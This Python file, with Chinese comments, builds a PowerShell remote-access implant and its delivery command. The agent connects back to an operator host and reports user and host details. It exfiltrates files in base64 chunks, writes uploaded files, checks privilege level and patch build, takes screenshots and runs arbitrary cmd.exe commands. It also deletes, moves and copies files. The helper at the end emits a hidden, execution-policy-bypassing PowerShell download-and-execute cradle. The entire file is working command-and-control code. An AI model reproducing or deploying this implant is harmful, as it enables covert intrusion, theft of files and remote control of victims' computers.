# -*- coding: utf-8 -*-
"""目标端 PowerShell 脚本模板与下发命令构造（脚本一次下发，行协议常驻）。"""
from __future__ import annotations


# --------------------------------------------------------------------------
# 目标端 PowerShell 脚本（脚本一次下发，行协议常驻）
# --------------------------------------------------------------------------
AGENT_PS = r"""$ErrorActionPreference = 'SilentlyContinue'
$srv = '%(srv)s'
$port = %(port)d
$client = New-Object Net.Sockets.TcpClient
try { $client.Connect($srv, $port) } catch { exit 1 }
$stream = $client.GetStream()
$reader = New-Object IO.StreamReader($stream, [Text.Encoding]::ASCII)
$writer = New-Object IO.StreamWriter($stream, [Text.Encoding]::ASCII)
$writer.AutoFlush = $true

function B64S([string]$s) { [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($s)) }
function B64D([string]$s) { [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s)) }
function Send([string]$line) { $writer.WriteLine($line) }
function SendBlob([string]$tag, [byte[]]$bytes) {
    $b = [Convert]::ToBase64String($bytes)
    Send ($tag + 'B ' + $b.Length)
    $i = 0
    while ($i -lt $b.Length) {
        $n = [Math]::Min(4096, $b.Length - $i)
        Send $b.Substring($i, $n)
        $i += $n
    }
    Send ($tag + 'E')
}

$sid = (Get-Process -Id $PID).SessionId
$hostname = $env:COMPUTERNAME
Send ('HELLO ' + (whoami) + '|' + $sid + '|' + $hostname)

while ($true) {
    $line = $reader.ReadLine()
    if ($line -eq $null) { break }
    if ($line.Trim() -eq '') { continue }
    $sp = $line.Split(' ')
    $c = $sp[0]
    if ($c -eq 'PING') {
        Send ('PONG ' + (Get-Date -Format 'o'))
    } elseif ($c -eq 'INFO') {
        $os = (Get-CimInstance Win32_OperatingSystem).Caption
        Send ('INFO ' + (B64S ((whoami) + '|' + $sid + '|' + $hostname + '|' + $os)))
    } elseif ($c -eq 'PWD') {
        Send ('PWD ' + (B64S ((Get-Location).Path)))
    } elseif ($c -eq 'STAT') {
        $path = B64D($sp[1])
        try {
            if (Test-Path -LiteralPath $path) {
                $it = Get-Item -LiteralPath $path -Force
                $t = 'F'; if ($it.PSIsContainer) { $t = 'D' }
                $ticks = 0
                try { $ticks = $it.LastWriteTimeUtc.Ticks } catch { }
                $len = 0
                try { $len = $it.Length } catch { }
                if ($len -eq $null) { $len = 0 }
                Send ('STAT ' + (B64S ($it.FullName)) + '|' + $len + '|' + $ticks + '|' + $t)
            } else {
                Send 'ERR ' + (B64S ('not found: ' + $path))
            }
        } catch {
            Send 'ERR ' + (B64S $_.Exception.Message)
        }
    } elseif ($c -eq 'LS') {
        $path = B64D($sp[1])
        if (-not (Test-Path -LiteralPath $path)) {
            Send 'ERR ' + (B64S ('not found: ' + $path))
        } else {
            $items = @(Get-ChildItem -LiteralPath $path -Force -ErrorAction SilentlyContinue)
            Send ('LSB ' + $items.Count)
            foreach ($it in $items) {
                $t = 'F'; if ($it.PSIsContainer) { $t = 'D' }
                $ticks = 0
                try { $ticks = $it.LastWriteTimeUtc.Ticks } catch { }
                $len = 0
                try { $len = $it.Length } catch { }
                if ($len -eq $null) { $len = 0 }
                Send ('E ' + (B64S ($it.Name)) + '|' + $len + '|' + $ticks + '|' + $t)
            }
            Send 'LSE'
        }
    } elseif ($c -eq 'GETB') {
        $path = B64D($sp[1]); $off = [int64]$sp[2]; $len = [int]$sp[3]
        try {
            $fs = [IO.File]::Open($path, 'Open', 'Read', 'ReadWrite')
            $fs.Seek($off, 'Begin') | Out-Null
            $buf = New-Object byte[] $len
            $n = $fs.Read($buf, 0, $len)
            $fs.Close()
            $out = New-Object byte[] $n
            [Array]::Copy($buf, $out, $n)
            SendBlob 'DB' $out
        } catch {
            Send 'ERR ' + (B64S ($_.Exception.Message))
        }
    } elseif ($c -eq 'PUTB') {
        $path = B64D($sp[1]); $total = [int64]$sp[2]
        try {
            $fs = [IO.File]::Create($path)
            Send 'READY'
            $got = 0
            while ($true) {
                $l = $reader.ReadLine()
                if ($l -eq 'DONE' -or $l -eq $null) { break }
                try {
                    $buf = [Convert]::FromBase64String($l)
                    $fs.Write($buf, 0, $buf.Length)
                    $got += $buf.Length
                } catch { }
            }
            $fs.Close()
            Send ('PUTOK ' + $got)
        } catch {
            Send 'ERR ' + (B64S ($_.Exception.Message))
        }
    } elseif ($c -eq 'ELEV') {
        # 身份与提权判定：只读，不改任何系统状态。
        # 回 ELEV <b64>(身份|管理员|SYSTEM|构建.UBR)，构建号取注册表 CurrentBuildNumber+UBR
        # （platform.version() 通常没有 UBR，缺它就无法和修复基线比较）。
        try {
            $id = (whoami)
            $admin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
            $sys = '0'; if ($id -match '(?i)system$') { $sys = '1' }
            $a = '0'; if ($admin) { $a = '1' }
            $cv = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
            $ver = "$($cv.CurrentBuildNumber).$($cv.UBR)"
            Send ('ELEV ' + (B64S ($id + '|' + $a + '|' + $sys + '|' + $ver)))
        } catch {
            $m = $_.Exception.Message
            if (-not $m) { $m = $_.Exception.GetType().FullName }
            Send 'ERR ' + (B64S ('elev failed: ' + $m))
        }
    } elseif ($c -eq 'SHOT') {
        # 三处会失败，而且必须说清是哪一处（老版本只有一句 "shot failed: <原文>"，
        # 现场分不清是缺依赖、会话 0，还是桌面被锁）：
        #   ① Agent 被 MMPC 服务拉起 → 会话 0：那里没有交互桌面，CopyFromScreen 抛
        #      "The handle is invalid"，一个像素都拿不到；
        #   ② PowerShell 7 默认没有 System.Windows.Forms（要 Windows Desktop Runtime）；
        #   ③ 目标机锁屏：能截到，但只有一张黑图。
        try {
            if ("$sid" -eq '0') {
                throw 'Agent 运行在会话 0（服务会话），该会话没有交互桌面，截不到图'
            }
            try {
                Add-Type -AssemblyName System.Windows.Forms -ErrorAction Stop
                Add-Type -AssemblyName System.Drawing -ErrorAction Stop
            } catch {
                throw '目标机缺 System.Windows.Forms / System.Drawing（PowerShell 7 常见）：改用 powershell.exe，或安装 Windows Desktop Runtime'
            }
            $r = [Windows.Forms.SystemInformation]::VirtualScreen
            $bmp = New-Object System.Drawing.Bitmap $r.Width, $r.Height
            $g = [System.Drawing.Graphics]::FromImage($bmp)
            $ms = $null
            try {
                $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $bmp.Size)
                $ms = New-Object IO.MemoryStream
                $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
                SendBlob 'SHOT' $ms.ToArray()
            } finally {
                if ($ms) { $ms.Dispose() }
                if ($g) { $g.Dispose() }
                if ($bmp) { $bmp.Dispose() }
            }
        } catch {
            $m = $_.Exception.Message
            if (-not $m) { $m = $_.Exception.GetType().FullName }
            Send 'ERR ' + (B64S ('shot failed: ' + $m))
        }
    } elseif ($c -eq 'EXEC') {
        # 注意：PS 版 EXEC 没有超时兜底（cmd.exe 输出经 Out-String 会一直等），
        # Python 版已加 kill+communicate 超时；此处保持已验证行为，不要顺手改。
        $cmd = B64D($sp[1])
        try {
            $out = (& cmd.exe /c $cmd 2>&1 | Out-String)
        } catch {
            $out = $_.Exception.Message
        }
        SendBlob 'XB' ([Text.Encoding]::UTF8.GetBytes($out))
    } elseif ($c -eq 'MKDIR') {
        # 删除/移动/复制的旧实现一律没写 -ErrorAction Stop：PowerShell 默认 ErrorAction=Continue，
        # 单个文件被占用/无权限只是往错误流打一行就继续，循环体里没有任何东西把它变成异常，
        # 于是照样 Send 'OK' —— 界面上就是「点了删除，什么都没发生，也没有任何提示」。
        # 现在两份都做：① -ErrorAction Stop 让部分失败直接抛；② 事后 Test-Path 复核终态。
        $p = B64D($sp[1])
        try {
            New-Item -ItemType Directory -Path $p -Force -ErrorAction Stop | Out-Null
            if (-not (Test-Path -LiteralPath $p)) {
                Send 'ERR ' + (B64S ('创建后目录不存在: ' + $p))
            } else { Send 'OK' }
        } catch { Send 'ERR ' + (B64S ('新建目录失败: ' + $_.Exception.Message)) }
    } elseif ($c -eq 'RM') {
        $p = B64D($sp[1])
        try {
            Remove-Item -LiteralPath $p -Recurse -Force -ErrorAction Stop
            if (Test-Path -LiteralPath $p) {
                Send 'ERR ' + (B64S ('删除未完成，路径仍存在（被占用或无权限）: ' + $p))
            } else { Send 'OK' }
        } catch { Send 'ERR ' + (B64S ('删除失败: ' + $_.Exception.Message)) }
    } elseif ($c -eq 'REN') {
        $s = B64D($sp[1]); $d = B64D($sp[2])
        try {
            Move-Item -LiteralPath $s -Destination $d -Force -ErrorAction Stop
            if (-not (Test-Path -LiteralPath $d)) {
                Send 'ERR ' + (B64S ('移动后目标不存在: ' + $d))
            } else { Send 'OK' }
        } catch { Send 'ERR ' + (B64S ('改名/移动失败: ' + $_.Exception.Message)) }
    } elseif ($c -eq 'CP') {
        $s = B64D($sp[1]); $d = B64D($sp[2])
        try {
            Copy-Item -LiteralPath $s -Destination $d -Recurse -Force -ErrorAction Stop
            if (-not (Test-Path -LiteralPath $d)) {
                Send 'ERR ' + (B64S ('复制后目标不存在: ' + $d))
            } else { Send 'OK' }
        } catch { Send 'ERR ' + (B64S ('复制失败: ' + $_.Exception.Message)) }
    } elseif ($c -eq 'BYE') {
        break
    }
}
$client.Close()
"""


def build_agent_script(srv, port):
    """生成目标端脚本：$srv 为回连地址，$port 为反连端口。"""
    return (AGENT_PS % {"srv": srv, "port": int(port)}).encode("utf-8")


def build_agent_cmd3(http_host, http_port, path="/agent.ps1"):
    """构造下发命令（cmd3 字段）：从本机 HTTP 拉脚本并就地执行。"""
    url = "http://%s:%d%s" % (http_host, int(http_port), path)
    return ("powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass "
            "-Command \"IEX((New-Object Net.WebClient).DownloadString('%s'))\"" % url)
